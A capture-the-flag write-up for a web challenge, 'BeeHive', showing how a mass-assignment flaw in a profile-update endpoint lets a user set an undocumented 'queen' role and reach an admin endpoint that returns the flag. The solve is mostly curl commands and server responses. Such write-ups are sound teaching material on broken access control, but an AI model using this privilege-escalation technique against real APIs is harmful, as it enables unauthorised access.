# zzzzzzzz

| | |
|---|---|
| **Section** | ITSOS CTF 2026 |
| **Category** | web |
| **Solves** | 1 (first blood) |

## Overview

The target is a small JSON API called **BeeHive**. The root returns a service banner that points to the documentation:

```json
{"message":"zzzzzzz... benvenut* nell'alveare. Documentazione: /api/v1/docs","service":"BeeHive API","version":"1.0"}
```

`/api/v1/docs` lists five endpoints:

| Method | Path | Auth | Body |
|---|---|---|---|
| POST | `/api/v1/register` | no | `username`, `password` |
| POST | `/api/v1/login` | no | `username`, `password` |
| GET | `/api/v1/users/me` | Bearer | — |
| PATCH | `/api/v1/users/me` | Bearer | `bio`, `email` |
| GET | `/api/v1/hives` | Bearer | — |

The description ("a bee keeps buzzing me, who knows if it has the right checks") points at broken access control. The interesting part is not the documented surface but what the server actually accepts.

## Solve

I registered a normal account and logged in:

```bash
curl -s -X POST https://zzzzzzzz.ferlante.it/api/v1/register \
  -H 'Content-Type: application/json' \
  -d '{"username":"ape123","password":"pass1234"}'

curl -s -X POST https://zzzzzzzz.ferlante.it/api/v1/login \
  -H 'Content-Type: application/json' \
  -d '{"username":"ape123","password":"pass1234"}'
```

The login returns a custom bearer token, not a JWT:

```json
{"token":"Mw.axfsYw.aKJxaf-w5MLnLyBjSIgjC20qPZA","token_type":"Bearer"}
```

The token has three dot-separated parts. Base64url-decoding the first one gives the user id (`Mw` → `3`), so the shape is `base64(id).nonce.signature`. That looks like an obvious IDOR: change the first segment and become another user. It does not work. Rewriting the id while keeping the signature returns:

```json
{"error":"Bzzz! Token non valido o scaduto"}
```

The signature is actually verified, so the token is a dead end.

`GET /api/v1/users/me` confirms the starting role:

```json
{"bio":"","email":"","id":3,"role":"worker","username":"ape123"}
```

The real bug is in `PATCH /api/v1/users/me`. The documentation only mentions `bio` and `email`, but the handler does not filter the JSON body. It binds whatever fields are present onto the user object, including `role`:

```bash
curl -s -X PATCH https://zzzzzzzz.ferlante.it/api/v1/users/me \
  -H "Authorization: Bearer $T" \
  -H 'Content-Type: application/json' \
  -d '{"role":"queen"}'
```

```json
{"message":"Profilo aggiornato","user":{"bio":"","email":"","id":3,"role":"queen","username":"ape123"}}
```

The promotion is persisted, and the next `/users/me` returns `"role":"queen"`. One detail is worth noting: `role=admin` is rejected with `{"error":"Ruolo non valido. Ammessi: worker, drone"}`, while `queen` is accepted. The validation is partial and inconsistent, which is exactly the "wrong checks" the challenge is about. `worker` and `drone` are the documented roles; the privileged one is simply not in the list the error message advertises.

With the new role I probed the obvious administrative paths. `/api/v1/admin` answers only for the queen:

```bash
curl -s -H "Authorization: Bearer $T" https://zzzzzzzz.ferlante.it/api/v1/admin
```

```json
{"message":"Lunga vita alla regina ape123!","royal_endpoints":["/api/v1/admin/royal-jelly"]}
```

The endpoint advertises a second one, and that is the flag:

```bash
curl -s -H "Authorization: Bearer $T" \
  https://zzzzzzzz.ferlante.it/api/v1/admin/royal-jelly
```

```json
{"flag":"flag{...}","message":"La pappa reale è servita 👑🐝"}
```

The flag was accepted.